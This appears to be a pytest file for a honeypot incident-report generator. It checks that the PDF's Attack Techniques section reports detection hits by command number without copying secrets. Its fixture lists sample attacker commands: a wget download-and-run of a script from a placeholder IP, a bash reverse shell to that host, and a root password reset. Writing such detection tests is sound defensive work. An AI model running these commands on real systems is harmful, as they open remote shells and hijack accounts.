"""D-427: the PDF report's Attack Techniques section (cdp-detect-v1 on the raw commands; command numbers only)."""
import json

from ai_core.reports import pdf, report_doc
from ai_core.reports.service import REPORT_VERSION, report_id_for
from tests.phase17_helpers import make_event, mini_world, service

CMDS = ["uname -a", "wget http://198.51.100.7/x.sh", "chmod +x x.sh", "./x.sh",
        "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "echo 'root:Zq9Secret' | chpasswd", "frobnicate --now"]


def world(tmp_path, cmds):
    ev = [make_event("t0", "cowrie.session.connect", "2026-12-02T09:00:00.000000Z", dst_port=2222, protocol="ssh"),
          make_event("t0", "cowrie.login.success", "2026-12-02T09:00:01.000000Z", username="root", password="pw")]
    ev += [make_event("t0", "cowrie.command.input", f"2026-12-02T09:00:{2 + i:02d}.000000Z", input=c) for i, c in enumerate(cmds)]
    ev.append(make_event("t0", "cowrie.session.closed", "2026-12-02T09:01:00.000000Z", duration=60))
    conn = mini_world(tmp_path, ev)
    return conn, service(conn, tmp_path / "r", now=lambda: "2026-12-03T00:00:00.000000Z")


def pdf_text(tmp_path) -> str:
    return " ".join(pdf.extract_text((tmp_path / "r" / f"{report_id_for('t0')}.pdf").read_bytes()).split())


def test_content_carries_detections_and_intent_without_command_text(tmp_path):
    _, s = world(tmp_path, CMDS)
    c = s.content("t0", "x")
    rules = [d["rule_id"] for d in c["detections"]["detections"]]
    assert {"DET-DIS-001", "DET-EXE-001", "DET-EXE-004", "DET-EXE-003", "DET-OTH-001", "DET-PER-004"} <= set(rules)
    assert c["detections"]["unexplained_commands"] == [7]
    assert {r["label"] for r in c["intent"]} >= {"Other", "Persistence"}
    blob = json.dumps(c["detections"]) + json.dumps(c["intent"])
    assert "Zq9Secret" not in blob and "198.51.100.7" not in blob     # numbers only; the password is detected, not copied


def test_the_pdf_has_the_section_with_techniques_sources_and_unexplained_commands(tmp_path):
    _, s = world(tmp_path, CMDS)
    s.generate("t0")
    text = pdf_text(tmp_path)
    assert REPORT_VERSION == "cdp-report-v4" and "Attack Techniques" in text
    assert "T1059.004 Unix Shell: reverse shell" in text and "critical" in text and "#5" in text
    assert "Labels by source" in text and "technique rules only" in text
    assert "Commands no rule explains: #7." in text
    assert "Zq9Secret" not in text and "cdp-detect-v1@sha256:" in text
    assert text.index("What the Classifier Said") < text.index("Attack Techniques") < text.index("Containment")


def test_a_session_without_commands_says_so(tmp_path):
    _, s = world(tmp_path, [])
    s.generate("t0")
    assert "No technique rule matched a command of this session." in pdf_text(tmp_path)


def test_content_built_before_v4_still_renders_without_the_section(tmp_path):
    _, s = world(tmp_path, CMDS)
    c = s.content("t0", "x")
    del c["detections"], c["intent"]
    doc = report_doc.build(c)
    assert doc.blocks and all(title != "Attack Techniques" for _, _, title, _ in doc.toc)
    assert "detection_note" in report_doc.TEXT and any(t.startswith("Techniques.") for t, _ in report_doc.TEXT["limits"])
